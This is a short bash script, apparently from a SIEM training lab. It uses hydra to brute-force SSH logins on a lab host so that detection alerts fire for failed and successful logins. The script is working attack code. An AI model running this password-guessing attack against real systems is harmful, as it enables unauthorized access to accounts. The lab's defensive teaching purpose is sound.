#!/bin/bash
# SIEM lab attack #1 — SSH brute force against web-server's sshd.
# The password list includes the real password (qwerty123), so the attack
# both fails many times (auth-failure alerts) and succeeds once
# (successful-login alert).
set -u
TARGET="${1:-web-server}"
USER="${2:-student}"

echo "[bruteforce] attacking sshd on ${TARGET} (user: ${USER}) ..."
hydra -l "$USER" -P /opt/attacks/wordlist.txt -t 4 -f -v "$TARGET" ssh
rc=$?
echo "[bruteforce] done (hydra exit: $rc). Valid credentials, if found, are shown above."
exit $rc
